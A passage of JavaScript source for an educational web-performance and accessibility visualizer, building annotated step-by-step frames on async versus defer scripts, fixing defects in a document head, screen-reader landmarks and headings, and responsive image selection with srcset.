                const p1 = bar(0, 30, "parsed", "n-done");
                const stop1 = bar(30, 42, "pause", "n-out");
                const appDone = [bar(5, 30, "fetched", "n-done"), bar(30, 42, "run #1", "n-out")];
                return buildTraceFrames([
                    {
                        stage: stackHTML(
                            codeHTML(["<script async src=\"vendor.js\"></script>", "<script async src=\"app.js\"></script>", "<main id=\"app\">Dashboard</main>"], { 0: "is-act", 1: "is-act" }),
                            factRow("download", [{ t: "vendor.js: 90 ms", c: "is-cmp" }, { t: "app.js: 25 ms", c: "is-cmp" }, { t: "app.js uses vendor.js", c: "is-act" }])
                        ),
                        note: "Two <code>async</code> scripts. <code>vendor.js</code> is first in the HTML but large (<code>90 ms</code>); <code>app.js</code> is small (<code>25 ms</code>) and calls code from <code>vendor.js</code>.",
                    },
                    {
                        stage: time(15, [["HTML parser", [bar(0, 15, "parse", "n-act")]], ["vendor.js", [bar(5, 15, "fetch", "n-act")]], ["app.js", [bar(5, 15, "fetch", "n-act")]]]),
                        note: "<code>t = 5 ms</code>. The parser meets both tags. Both downloads start at once, and the parser continues without a pause.",
                    },
                    {
                        stage: time(30, [["HTML parser", [bar(0, 30, "parsing", "n-act")]], ["vendor.js", [bar(5, 30, "fetching", "n-act")]], ["app.js", [bar(5, 30, "fetched", "n-done")]]]),
                        note: "<code>t = 30 ms</code>. <code>app.js</code> arrives first, because it is smaller. <code>vendor.js</code> still needs <code>65 ms</code>.",
                    },
                    {
                        stage: stackHTML(
                            time(36, [["HTML parser", [p1, bar(30, 36, "", "n-out")]], ["vendor.js", [bar(5, 36, "fetching", "n-act")]], ["app.js", [bar(5, 30, "fetched", "n-done"), bar(30, 42, "run #1", "n-out")]]]),
                            factRow("app.js", [{ t: "calls vendor code", c: "is-act" }, { t: "ReferenceError: vendor is not defined", c: "is-bad" }])
                        ),
                        note: "An <code>async</code> script runs as soon as it arrives. The parser pauses and <code>app.js</code> runs first, although it is second in the HTML. The code of <code>vendor.js</code> is not there yet: error.",
                    },
                    {
                        stage: time(60, [["HTML parser", [p1, stop1, bar(42, 60, "parsing", "n-act")]], ["vendor.js", [bar(5, 60, "fetching", "n-act")]], ["app.js", appDone]]),
                        note: "<code>t = 42 ms</code>. After a pause of <code>12 ms</code> the parser continues. <code>vendor.js</code> is still on the network.",
                    },
                    {
                        stage: time(95, [["HTML parser", [p1, stop1, bar(42, 95, "parsing", "n-act")]], ["vendor.js", [bar(5, 95, "fetched", "n-done")]], ["app.js", appDone]]),
                        note: "<code>t = 95 ms</code>. <code>vendor.js</code> arrives at last. It will also run at once, whatever the parser is doing.",
                    },
                    {
                        stage: time(107, [["HTML parser", [p1, stop1, bar(42, 95, "parsed", "n-done"), bar(95, 107, "pause", "n-out")]], ["vendor.js", [bar(5, 95, "fetched", "n-done"), bar(95, 107, "run #2", "n-act")]], ["app.js", appDone]]),
                        note: "The parser pauses a second time and <code>vendor.js</code> runs. Run order: <code>app.js</code>, then <code>vendor.js</code>. That is the order of arrival, not the order in the HTML.",
                    },
                    {
                        stage: time(124, [["HTML parser", [p1, stop1, bar(42, 95, "parsed", "n-done"), bar(95, 107, "pause", "n-out"), bar(107, 124, "parsed", "n-done")]], ["vendor.js", [bar(5, 95, "fetched", "n-done"), bar(95, 107, "run #2", "n-done")]], ["app.js", appDone]]),
                        note: "<code>t = 124 ms</code>. Parsing ends after two pauses of <code>12 ms</code>. The page is there, but <code>app.js</code> has already failed.",
                    },
                    {
                        stage: stackHTML(
                            factRow("first visit", [{ t: "app.js, then vendor.js", c: "is-cmp" }, { t: "error", c: "is-bad" }]),
                            factRow("from cache", [{ t: "vendor.js, then app.js", c: "is-cmp" }, { t: "works", c: "is-done" }])
                        ),
                        note: "On the next visit both files may come from the cache in the other order, and the page works. The bug appears only sometimes, which makes it hard to find.",
                    },
                    {
                        stage: factRow("use async for", [{ t: "analytics.js", c: "is-done" }, { t: "needs no other script", c: "is-done" }, { t: "needs no finished DOM", c: "is-done" }]),
                        note: "<b>Conclusion.</b> <code>async</code> downloads in parallel but runs in the order of arrival. Use it only for independent scripts such as analytics.",
                    },
                ]);
            }
            const appWait = (to) => [bar(5, 30, "fetched", "n-done"), bar(30, to, to > 60 ? "ready, waits its turn" : "waits", "n-cmp")];
            const vendorDone = bar(5, 95, "fetched", "n-done");
            const dom = bar(0, 100, "whole DOM built, no pause", "n-done");
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        codeHTML(["<script defer src=\"vendor.js\"></script>", "<script defer src=\"app.js\"></script>", "<main id=\"app\">Dashboard</main>"], { 0: "is-act", 1: "is-act" }),
                        factRow("download", [{ t: "vendor.js: 90 ms", c: "is-cmp" }, { t: "app.js: 25 ms", c: "is-cmp" }, { t: "app.js uses vendor.js", c: "is-act" }])
                    ),
                    note: "Two <code>defer</code> scripts in <code>&lt;head&gt;</code>. <code>vendor.js</code> is first in the HTML but large (<code>90 ms</code>); <code>app.js</code> is small (<code>25 ms</code>), calls code from <code>vendor.js</code> and reads <code>#app</code>.",
                },
                {
                    stage: time(15, [["HTML parser", [bar(0, 15, "parse", "n-act")]], ["vendor.js", [bar(5, 15, "fetch", "n-act")]], ["app.js", [bar(5, 15, "fetch", "n-act")]]]),
                    note: "<code>t = 5 ms</code>. The parser meets both tags. Both downloads start at once, and the parser continues without a pause.",
                },
                {
                    stage: time(30, [["HTML parser", [bar(0, 30, "parsing", "n-act")]], ["vendor.js", [bar(5, 30, "fetching", "n-act")]], ["app.js", [bar(5, 30, "fetched", "n-done")]]]),
                    note: "<code>t = 30 ms</code>. <code>app.js</code> arrives first. With <code>async</code> it would run now. With <code>defer</code> it waits: the DOM is not complete, and <code>vendor.js</code> comes before it in the HTML.",
                },
                {
                    stage: time(60, [["HTML parser", [bar(0, 60, "parsing <body>", "n-act")]], ["vendor.js", [bar(5, 60, "fetching", "n-act")]], ["app.js", appWait(60)]]),
                    note: "<code>t = 60 ms</code>. The parser is inside <code>&lt;body&gt;</code> and creates <code>&lt;main id=\"app\"&gt;</code>. <code>app.js</code> waits, <code>vendor.js</code> is still downloading.",
                },
                {
                    stage: time(95, [["HTML parser", [bar(0, 95, "parsing <body>", "n-act")]], ["vendor.js", [vendorDone]], ["app.js", appWait(95)]]),
                    note: "<code>t = 95 ms</code>. <code>vendor.js</code> has arrived too. Both files are ready, but the parser still has <code>5 ms</code> of HTML to read, so nothing runs.",
                },
                {
                    stage: time(100, [["HTML parser", [dom]], ["vendor.js", [vendorDone]], ["app.js", appWait(100)]]),
                    note: "<code>t = 100 ms</code>. Parsing is finished and was never stopped. Every element, <code>#app</code> included, is in the DOM. Now the deferred scripts may run.",
                },
                {
                    stage: time(112, [["HTML parser", [dom]], ["vendor.js", [vendorDone, bar(100, 112, "run #1", "n-act")]], ["app.js", appWait(112)]]),
                    note: "<code>vendor.js</code> runs first, because it is first in the HTML. The download time does not matter for the order.",
                },
                {
                    stage: stackHTML(
                        time(124, [["HTML parser", [dom]], ["vendor.js", [vendorDone, bar(100, 112, "run #1", "n-done")]], ["app.js", [bar(5, 30, "fetched", "n-done"), bar(30, 112, "ready, waits its turn", "n-cmp"), bar(112, 124, "run #2", "n-act")]]]),
                        factRow("app.js", [{ t: "vendor code: defined", c: "is-done" }, { t: "querySelector(\"#app\"): <main>", c: "is-done" }])
                    ),
                    note: "<code>app.js</code> runs second. The code of <code>vendor.js</code> is already there, and <code>querySelector(\"#app\")</code> finds the element.",
                },
                {
                    stage: time(null, [["HTML parser", [dom, { at: 124 / T, label: "DCL", state: "n-done" }]], ["vendor.js", [vendorDone, bar(100, 112, "run #1", "n-done")]], ["app.js", [bar(5, 30, "fetched", "n-done"), bar(30, 112, "ready, waited", "n-done"), bar(112, 124, "run #2", "n-done")]]]),
                    note: "<b>Conclusion.</b> <code>defer</code> (and <code>type=\"module\"</code>) downloads in parallel, never stops the parser, and runs the scripts in document order just before <code>DOMContentLoaded</code> (DCL).",
                },
            ]);
        },
    };

    VIZ["q02-head-audit"] = {
        title: "Document <head> Audit: Fixing 4 Production Startup Defects",
        legend: [["lg-out", "defect"], ["lg-done", "fixed and checked"], ["lg-act", "line being read"]],
        options: [
            { value: "fixed", label: "Optimal: Standards Mode + crossorigin + module" },
            { value: "broken", label: "Baseline: 4-Defect Legacy <head>" },
        ],
        build(opt = "fixed") {
            const L = {
                html0: "<html>",
                doctype: "<!DOCTYPE html>",
                html1: "<html lang=\"en\">",
                head: "<head>",
                charset: "  <meta charset=\"UTF-8\">",
                vp0: "  <meta name=\"viewport\" content=\"..., user-scalable=no\">",
                vp1: "  <meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">",
                pre0: "  <link rel=\"preload\" as=\"font\" href=\"/fonts/geist.woff2\">",
                pre1: "  <link rel=\"preload\" as=\"font\" href=\"/fonts/geist.woff2\" crossorigin>",
                css: "  <link rel=\"stylesheet\" href=\"/styles.css\">",
                js0: "  <script src=\"/app.js\"></script>",
                js1: "  <script type=\"module\" src=\"/app.js\"></script>",
                end: "</head>",
                body: "<body><main id=\"app\">Dashboard</main></body>",
            };
            const broken = [L.html0, L.head, L.vp0, L.pre0, L.css, L.js0, L.end, L.body];
            if (opt === "broken") {
                const view = (marks, ...rows) => stackHTML(codeHTML(broken, marks), ...rows);
                return buildTraceFrames([
                    {
                        stage: view({}),
                        note: "This document looks harmless, and the page loads. But four lines are wrong. Read it from the top, as the browser does.",
                    },
                    {
                        stage: view({ 0: "is-out" }, factRow("compatMode", [{ t: "\"BackCompat\"", c: "is-bad" }, { t: "Quirks Mode", c: "is-bad" }, { t: "no lang", c: "is-bad" }])),
                        note: "Line 1. There is no <code>&lt;!DOCTYPE html&gt;</code>, so the browser switches to Quirks Mode and follows layout rules from the 1990s. <code>&lt;html&gt;</code> has no <code>lang</code> either, so a screen reader must guess the language.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out" }, factRow("pinch to zoom", [{ t: "blocked", c: "is-bad" }, { t: "fails WCAG 1.4.4", c: "is-bad" }])),
                        note: "Line 3. <code>user-scalable=no</code> turns off pinch-to-zoom. A user with low vision cannot make small text larger.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out", 3: "is-act" }, factRow("network", [{ t: "1. preload geist.woff2 (no CORS)", c: "is-act" }])),
                        note: "Line 4. The preload starts the font download early, which is good. But without <code>crossorigin</code> the request is made in no-CORS mode.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out", 3: "is-out" }, factRow("network", [{ t: "1. preload geist.woff2 (no CORS)", c: "is-ghost" }, { t: "2. @font-face geist.woff2 (CORS)", c: "is-bad" }])),
                        note: "Later the <code>@font-face</code> rule asks for the same file in CORS mode. The two requests do not match, so the preloaded copy cannot be used: the font is downloaded twice.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out", 3: "is-out", 5: "is-act" }, factRow("parser", [{ t: "stops at line 6", c: "is-act" }, { t: "line 8 is not read yet", c: "is-cmp" }])),
                        note: "Line 6. A plain script stops the parser. <code>app.js</code> is fetched and run while <code>&lt;body&gt;</code> on line 8 has not been read.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out", 3: "is-out", 5: "is-out", 7: "is-done" }, factRow("app.js", [{ t: "querySelector(\"#app\")", c: "is-act" }, { t: "null", c: "is-bad" }, { t: "TypeError", c: "is-bad" }])),
                        note: "<code>app.js</code> asks for <code>#app</code>. The element does not exist yet, so the answer is <code>null</code> and the script crashes on the next line.",
                    },
                    {
                        stage: view({ 0: "is-out", 2: "is-out", 3: "is-out", 5: "is-out" }, factRow("result", [{ t: "Quirks Mode", c: "is-bad" }, { t: "no zoom", c: "is-bad" }, { t: "font fetched 2 times", c: "is-bad" }, { t: "#app is null", c: "is-bad" }])),
                        note: "<b>Conclusion.</b> Four small mistakes in <code>&lt;head&gt;</code> give Quirks Mode, a WCAG failure, a wasted font download and a crash at startup.",
                    },
                ]);
            }
            const view = (lines, marks, ...rows) => stackHTML(codeHTML(lines, marks), ...rows);
            return buildTraceFrames([
                {
                    stage: view(broken, { 0: "is-out", 2: "is-out", 3: "is-out", 5: "is-out" }),
                    note: "The audit marked four lines. Fix them from the top, one line at a time.",
                },
                {
                    stage: view([L.doctype, L.html0, L.head, L.vp0, L.pre0, L.css, L.js0, L.end, L.body], { 0: "is-act", 3: "is-out", 4: "is-out", 6: "is-out" }, factRow("compatMode", [{ t: "\"CSS1Compat\"", c: "is-done" }, { t: "Standards Mode", c: "is-done" }])),
                    note: "Fix 1. <code>&lt;!DOCTYPE html&gt;</code> becomes line 1. <code>document.compatMode</code> is now <code>\"CSS1Compat\"</code>: the browser follows the current CSS rules.",
                },
                {
                    stage: view([L.doctype, L.html1, L.head, L.charset, L.vp0, L.pre0, L.css, L.js0, L.end, L.body], { 0: "is-cmp", 1: "is-act", 3: "is-act", 4: "is-out", 5: "is-out", 7: "is-out" }),
                    note: "<code>lang=\"en\"</code> tells screen readers which voice to use. <code>&lt;meta charset=\"UTF-8\"&gt;</code> goes first in <code>&lt;head&gt;</code>, inside the first 1024 bytes of the file.",
                },
                {
                    stage: view([L.doctype, L.html1, L.head, L.charset, L.vp1, L.pre0, L.css, L.js0, L.end, L.body], { 0: "is-cmp", 1: "is-cmp", 3: "is-cmp", 4: "is-act", 5: "is-out", 7: "is-out" }, factRow("pinch to zoom", [{ t: "works", c: "is-done" }, { t: "WCAG 1.4.4 passes", c: "is-done" }])),
                    note: "Fix 2. The viewport keeps <code>width=device-width, initial-scale=1</code> and loses <code>user-scalable=no</code>. The page fits the phone, and the user can zoom.",
                },
                {
                    stage: view([L.doctype, L.html1, L.head, L.charset, L.vp1, L.pre1, L.css, L.js0, L.end, L.body], { 0: "is-cmp", 1: "is-cmp", 3: "is-cmp", 4: "is-cmp", 5: "is-act", 7: "is-out" }, factRow("network", [{ t: "1. preload geist.woff2 (CORS)", c: "is-done" }, { t: "@font-face reuses it", c: "is-done" }])),
                    note: "Fix 3. With <code>crossorigin</code> the preload uses the same CORS mode as <code>@font-face</code>. The requests match, and the font is downloaded once.",
                },
                {
                    stage: view([L.doctype, L.html1, L.head, L.charset, L.vp1, L.pre1, L.css, L.js1, L.end, L.body], { 0: "is-cmp", 1: "is-cmp", 3: "is-cmp", 4: "is-cmp", 5: "is-cmp", 7: "is-act" }, factRow("parser", [{ t: "does not stop at line 8", c: "is-done" }, { t: "app.js downloads in parallel", c: "is-cmp" }])),
                    note: "Fix 4. <code>type=\"module\"</code> makes the script deferred. The parser goes straight on to <code>&lt;body&gt;</code> while <code>app.js</code> downloads.",
                },
                {
                    stage: view([L.doctype, L.html1, L.head, L.charset, L.vp1, L.pre1, L.css, L.js1, L.end, L.body], { 0: "is-cmp", 1: "is-cmp", 3: "is-cmp", 4: "is-cmp", 5: "is-cmp", 7: "is-cmp", 9: "is-act" }, factRow("app.js", [{ t: "runs after line 10 is parsed", c: "is-cmp" }, { t: "querySelector(\"#app\"): <main>", c: "is-done" }])),
                    note: "The module runs after the whole document is parsed. <code>&lt;main id=\"app\"&gt;</code> on line 10 exists, so <code>querySelector(\"#app\")</code> finds it.",
                },
                {
                    stage: factRow("result", [{ t: "Standards Mode", c: "is-done" }, { t: "zoom works", c: "is-done" }, { t: "font fetched 1 time", c: "is-done" }, { t: "#app is found", c: "is-done" }]),
                    note: "<b>Conclusion.</b> A doctype, <code>lang</code>, an early <code>charset</code>, a viewport that allows zoom, <code>crossorigin</code> on the font preload and a module script: six short changes remove all four defects.",
                },
            ]);
        },
    };

    VIZ["t03-landmarks-tree"] = {
        title: "DOM Landmarks & Sequential Heading Outline in the Accessibility Rotor",
        legend: [["lg-done", "added to a rotor list"], ["lg-act", "element being read"], ["lg-cmp", "not a landmark"], ["lg-idle", "not read yet"]],
        build() {
            const W = 820, H = 240;
            const nodes = {
                body: { x: 330, y: 12, w: 160, h: 36, label: "<body>" },
                hdr: { x: 24, y: 88, w: 170, h: 42, label: "<header>" },
                main: { x: 226, y: 88, w: 180, h: 42, label: "<main>" },
                aside: { x: 438, y: 88, w: 170, h: 42, label: "<aside>" },
                ftr: { x: 636, y: 88, w: 160, h: 42, label: "<footer>" },
                nav: { x: 24, y: 174, w: 170, h: 40, label: "<nav Primary>" },
                art: { x: 226, y: 174, w: 180, h: 40, label: "<article> h1, h2" },
            };
            const edges = [
                { a: "body", b: "hdr" }, { a: "body", b: "main" }, { a: "body", b: "aside" }, { a: "body", b: "ftr" },
                { a: "hdr", b: "nav" }, { a: "main", b: "art" },
            ];
            const roles = { hdr: "role: banner", nav: "role: navigation", main: "role: main", art: "role: article", aside: "role: complementary", ftr: "role: contentinfo" };
            const order = ["hdr", "nav", "main", "art", "aside", "ftr"];
            const names = { hdr: "banner", nav: "navigation \"Primary\"", main: "main", aside: "complementary", ftr: "contentinfo" };
            /* k = how many elements of `order` have been read; the last one is the active element */
            const view = (k, headings = [], jump = "") => {
                const n = { body: k ? "n-done" : "n-act" }, e = {}, sub = {}, label = {};
                order.slice(0, k).forEach((id, i) => {
                    n[id] = jump ? (id === jump ? "n-act" : "n-done") : i === k - 1 ? "n-act" : id === "art" ? "n-cmp" : "n-done";
                    /* header and main have a child below them, so their role goes into the label, not under the box */
                    if (id === "hdr" || id === "main") label[id] = `${nodes[id].label}: ${names[id]}`;
                    else sub[id] = roles[id];
                });
                if (k && !jump) e[edges.map((x) => `${x.a}>${x.b}`).find((key) => key.endsWith(`>${order[k - 1]}`))] = "e-act";
                if (jump) e["body>main"] = "e-act";
                const marks = order.slice(0, k).filter((id) => names[id]).map((id) => ({ t: names[id], c: jump ? (id === jump ? "is-act" : "is-ghost") : id === order[k - 1] ? "is-act" : "is-done" }));
                return stackHTML(
                    scene(W, H, nodes, edges, { n, e, sub, label }),
                    factRow("landmarks", marks.length ? marks : [{ t: "empty", c: "is-ghost" }]),
                    factRow("headings", headings.length ? headings.map((t, i) => ({ t, c: k === 4 && !jump ? "is-act" : "is-done" })) : [{ t: "empty", c: "is-ghost" }])
                );
            };
            const hs = ["level 1: Release Notes", "level 2: v2.4 Grid"];
            return buildTraceFrames([
                {
                    stage: view(0),
                    note: "A screen reader user rarely reads a page from top to bottom. The screen reader builds two jump lists from the DOM, <b>landmarks</b> and <b>headings</b>, and it starts at <code>&lt;body&gt;</code>.",
                },
                {
                    stage: view(1),
                    note: "<code>&lt;header&gt;</code> directly inside <code>&lt;body&gt;</code> gets the role <code>banner</code>. First entry in the landmark list.",
                },
                {
                    stage: view(2),
                    note: "<code>&lt;nav aria-label=\"Primary\"&gt;</code> gets the role <code>navigation</code>. The label makes its name unique: <code>navigation \"Primary\"</code>.",
                },
                {
                    stage: view(3),
                    note: "<code>&lt;main&gt;</code> gets the role <code>main</code>. A page has only one visible <code>&lt;main&gt;</code>, so this entry always means: the content starts here.",
                },
                {
                    stage: view(4, hs),
                    note: "<code>&lt;article&gt;</code> has the role <code>article</code>, which is not a landmark. But its <code>&lt;h1&gt;</code> and <code>&lt;h2&gt;</code> go into the heading list, in order and with their level.",
                },
                {
                    stage: view(5, hs),
                    note: "<code>&lt;aside&gt;</code> gets the role <code>complementary</code>: content beside the main content, such as a table of contents.",
                },
                {
                    stage: view(6, hs),
                    note: "<code>&lt;footer&gt;</code> directly inside <code>&lt;body&gt;</code> gets the role <code>contentinfo</code>. The whole DOM is read: 5 landmarks, 2 headings.",
                },
                {
                    stage: view(6, hs, "main"),
                    note: "Now the user opens the landmark list and picks <code>main</code>. The focus jumps over the header and all its links, straight to the content.",
                },
                {
                    stage: stackHTML(
                        factRow("semantic tags", [{ t: "5 landmarks", c: "is-done" }, { t: "2 headings", c: "is-done" }, { t: "1 key press to reach the content", c: "is-done" }]),
                        factRow("only <div>", [{ t: "0 landmarks", c: "is-bad" }, { t: "0 headings", c: "is-bad" }, { t: "Tab through every link", c: "is-bad" }])
                    ),
                    note: "<b>Conclusion.</b> Each semantic tag adds an entry to a jump list without any JavaScript. A page made only of <code>&lt;div&gt;</code> gives both lists nothing.",
                },
            ]);
        },
    };

    VIZ["q03-div-soup-refactor"] = {
        title: "Screen Reader Rotor: Div-Soup + h1->h4 Skip vs Semantic Landmarks",
        legend: [["lg-out", "no role / wrong level"], ["lg-done", "landmark or heading in the list"], ["lg-act", "line being read"]],
        options: [
            { value: "semantic", label: "Optimal: Landmarks + CSS Eyebrow + h1->h2" },
            { value: "divsoup", label: "Baseline: Div-Soup + <h4> Used for Small Font" },
        ],
        build(opt = "semantic") {
            const none = [{ t: "empty", c: "is-ghost" }];
            if (opt === "divsoup") {
                const lines = [
                    "<div class=\"top-bar\"><div class=\"nav\">...</div></div>",
                    "<div class=\"main\">",
                    "  <h4>ARCHITECTURE GUIDE</h4>",
                    "  <h1>Event-Driven Billing</h1>",
                    "  <h4>1. Idempotency Keys</h4>",
                    "</div>",
                    "<div class=\"sidebar\">On this page...</div>",
                ];
                const view = (marks, land, heads) => stackHTML(codeHTML(lines, marks), factRow("landmarks", land), factRow("headings", heads));
                const h4a = "level 4: ARCHITECTURE GUIDE", h1 = "level 1: Event-Driven Billing", h4b = "level 4: 1. Idempotency Keys";
                return buildTraceFrames([
                    {
                        stage: view({}, none, none),
                        note: "On screen this page looks fine: a top bar, an article, a sidebar. Now read the markup the way a screen reader does and fill its two jump lists.",
                    },
                    {
                        stage: view({ 0: "is-act" }, [{ t: "div.top-bar: no role", c: "is-bad" }, { t: "div.nav: no role", c: "is-bad" }], none),
                        note: "Line 1. A <code>&lt;div&gt;</code> has the role <code>generic</code>, whatever its class name says. Neither <code>.top-bar</code> nor <code>.nav</code> becomes a landmark.",
                    },
                    {
                        stage: view({ 0: "is-out", 1: "is-act", 6: "is-act" }, [{ t: "0 landmarks", c: "is-bad" }], none),
                        note: "Lines 2 and 7. <code>div.main</code> and <code>div.sidebar</code> are generic too. The landmark list stays empty, so the user must press Tab through every link to reach the content.",
                    },
                    {
                        stage: view({ 0: "is-out", 1: "is-out", 6: "is-out", 2: "is-act" }, [{ t: "0 landmarks", c: "is-bad" }], [{ t: h4a, c: "is-bad" }]),
                        note: "Line 3. The small label above the title is an <code>&lt;h4&gt;</code>, chosen because it looks small. The heading list now starts at level 4.",
                    },
                    {
                        stage: view({ 0: "is-out", 1: "is-out", 6: "is-out", 2: "is-out", 3: "is-act" }, [{ t: "0 landmarks", c: "is-bad" }], [{ t: h4a, c: "is-bad" }, { t: h1, c: "is-cmp" }]),
                        note: "Line 4. The real title is an <code>&lt;h1&gt;</code>, but it comes second. In the list the page title looks like something below the label.",
                    },
                    {
                        stage: view({ 0: "is-out", 1: "is-out", 6: "is-out", 2: "is-out", 4: "is-act" }, [{ t: "0 landmarks", c: "is-bad" }], [{ t: h4a, c: "is-bad" }, { t: h1, c: "is-cmp" }, { t: h4b, c: "is-bad" }]),
                        note: "Line 5. The first section is an <code>&lt;h4&gt;</code> again. From level 1 the list jumps to level 4: the reader asks where levels 2 and 3 are.",
                    },
                    {
                        stage: stackHTML(
                            factRow("landmarks", [{ t: "0 of 6", c: "is-bad" }]),
                            factRow("headings", [{ t: "h4 before h1", c: "is-bad" }, { t: "h1 to h4: skips h2 and h3", c: "is-bad" }]),
                            factRow("audit tool", [{ t: "3 problems reported", c: "is-bad" }])
                        ),
                        note: "The result of the walk: no landmark at all, and two heading problems. An audit tool such as axe-core reports all of them.",
                    },
                    {
                        stage: factRow("rule", [{ t: "tag = meaning", c: "is-done" }, { t: "CSS = size and look", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never choose a tag for its default look. Tags tell what the content is; CSS decides how big it is drawn.",
                    },
                ]);
            }
            const lines = [
                "<header><nav aria-label=\"Primary\">...</nav></header>",
                "<main>",
                "  <article>",
                "    <p class=\"eyebrow\">Architecture Guide</p>",
                "    <h1>Event-Driven Billing</h1>",
                "    <h2>1. Idempotency Keys</h2>",
                "  </article>",
                "</main>",
                "<aside aria-label=\"Table of contents\"><nav aria-label=\"On this page\">",
                "<footer>...</footer>",
            ];
            const view = (marks, land, heads) => stackHTML(codeHTML(lines, marks), factRow("landmarks", land), factRow("headings", heads));
            const L = (list, last) => list.map((t, i) => ({ t, c: i >= list.length - last ? "is-act" : "is-done" }));
            const l1 = ["banner", "navigation \"Primary\""], l2 = [...l1, "main"], l3 = [...l2, "complementary", "navigation \"On this page\"", "contentinfo"];
            const h1 = "level 1: Event-Driven Billing", h2 = "level 2: 1. Idempotency Keys";
            return buildTraceFrames([
                {
                    stage: view({}, none, none),
                    note: "The same page with semantic tags. It looks the same on screen. Read it line by line and watch the two jump lists fill.",
                },
                {
                    stage: view({ 0: "is-act" }, L(l1, 2), none),
                    note: "Line 1. <code>&lt;header&gt;</code> becomes <code>banner</code>, and <code>&lt;nav aria-label=\"Primary\"&gt;</code> becomes a navigation landmark with its own name.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-act", 2: "is-act" }, L(l2, 1), none),
                    note: "Lines 2 and 3. <code>&lt;main&gt;</code> becomes the <code>main</code> landmark. <code>&lt;article&gt;</code> marks a text that makes sense on its own; it is not a landmark.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-act" }, L(l2, 0), [{ t: "p.eyebrow: not a heading", c: "is-ghost" }]),
                    note: "Line 4. The small label is a <code>&lt;p class=\"eyebrow\"&gt;</code>. CSS makes it <code>0.75rem</code> and uppercase. It adds nothing to the heading list.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp", 4: "is-act" }, L(l2, 0), [{ t: h1, c: "is-act" }]),
                    note: "Line 5. The title is the first heading, and it has level 1. The list starts where it should.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp", 4: "is-cmp", 5: "is-act" }, L(l2, 0), [{ t: h1, c: "is-done" }, { t: h2, c: "is-act" }]),
                    note: "Line 6. The first section is an <code>&lt;h2&gt;</code>: level 1, then level 2, no level skipped. If the <code>&lt;h2&gt;</code> looks too big, its <code>font-size</code> is changed in CSS.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp", 4: "is-cmp", 5: "is-cmp", 8: "is-act", 9: "is-act" }, L(l3, 3), [{ t: h1, c: "is-done" }, { t: h2, c: "is-done" }]),
                    note: "Lines 9 and 10. <code>&lt;aside&gt;</code> becomes <code>complementary</code>, its inner <code>&lt;nav&gt;</code> a second navigation with another name, and <code>&lt;footer&gt;</code> becomes <code>contentinfo</code>.",
                },
                {
                    stage: stackHTML(
                        factRow("landmarks", [{ t: "6 of 6", c: "is-done" }]),
                        factRow("headings", [{ t: "h1, then h2", c: "is-done" }, { t: "0 levels skipped", c: "is-done" }]),
                        factRow("audit tool", [{ t: "0 problems", c: "is-done" }])
                    ),
                    note: "<b>Conclusion.</b> Six landmarks and a clean heading outline. Sighted users and screen reader users now get the same map of the page.",
                },
            ]);
        },
    };

    VIZ["t04-responsive-media"] = {
        title: "Browser srcset + sizes Candidate Picker Across Mobile & Retina Laptop",
        legend: [["lg-act", "being checked"], ["lg-done", "chosen file"], ["lg-out", "too small"], ["lg-cmp", "known value"]],
        options: [
            { value: "mobile-2x", label: "Mobile Phone (360px CSS, 2x DPR -> 800w)" },
            { value: "desktop-2x", label: "Retina Laptop (1440px CSS, 2x DPR -> 1600w)" },
        ],
        build(opt = "mobile-2x") {
            const mobile = opt === "mobile-2x";
            const vp = mobile ? 360 : 1440;
            const slot = vp >= 960 ? 720 : vp;
            const needed = slot * 2;
            const boxH = Math.floor((slot * 900) / 1600);
            const files = ["hero-400.avif (22KB)", "hero-800.avif (48KB)", "hero-1600.avif (165KB)"];
            const widths = [400, 800, 1600];
            const pick = widths.findIndex((w) => w >= needed);
            const device = factRow("device", [{ t: `viewport: ${vp}px`, c: "is-cmp" }, { t: "pixel ratio: 2", c: "is-cmp" }]);
            const need = factRow("needs", [{ t: `${slot} x 2 = ${needed} pixels wide`, c: "is-cmp" }]);
            const code = (marks) => codeHTML(["<img srcset=\"hero-400.avif 400w, hero-800.avif 800w, hero-1600.avif 1600w\"", "     sizes=\"(min-width: 960px) 720px, 100vw\"", "     width=\"1600\" height=\"900\" alt=\"...\">"], marks);
            /* Candidate i is being checked: earlier rows keep their verdict, later rows are still empty */
            const cand = (i) => {
                const rows = [["file", "width", `>= ${needed}?`, "verdict"]];
                const marks = { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head" };
                files.forEach((f, j) => {
                    const seen = j <= i;
                    rows.push([f, `${widths[j]}`, seen ? (widths[j] >= needed ? "yes" : "no") : "", seen ? (j < pick ? "too small" : j === pick ? "picked" : "not needed") : ""]);
                    if (j === i) marks[`${j + 1},0`] = marks[`${j + 1},1`] = "is-act";
                    if (seen) marks[`${j + 1},3`] = j < pick ? "is-out" : j === pick ? "is-done" : "is-cmp";
                });
                return stackHTML(need, dataGridHTML(rows, marks));
            };
            const candNote = (i) =>
                i < pick
                    ? `<code>${files[i].split(" ")[0]}</code> is <code>${widths[i]}</code> pixels wide. <code>${widths[i]} &lt; ${needed}</code>: too small, it would look blurry on this screen.`
                    : i === pick
                        ? `<code>${files[i].split(" ")[0]}</code> is <code>${widths[i]}</code> pixels wide. <code>${widths[i]} &gt;= ${needed}</code>: it is the smallest file that is big enough, so the browser picks it.`
                        : `<code>${files[i].split(" ")[0]}</code> would also be sharp, but it is bigger than needed: <code>165 KB</code> instead of <code>48 KB</code>. The phone saves <code>117 KB</code>.`;
            const frames = [
                {
                    stage: stackHTML(code({}), device),
                    note: `The browser must choose one of three files very early, before the CSS has arrived. It knows only two things: the viewport is <code>${vp}px</code> wide, and one CSS pixel is <code>2</code> screen pixels.`,
                },
                {
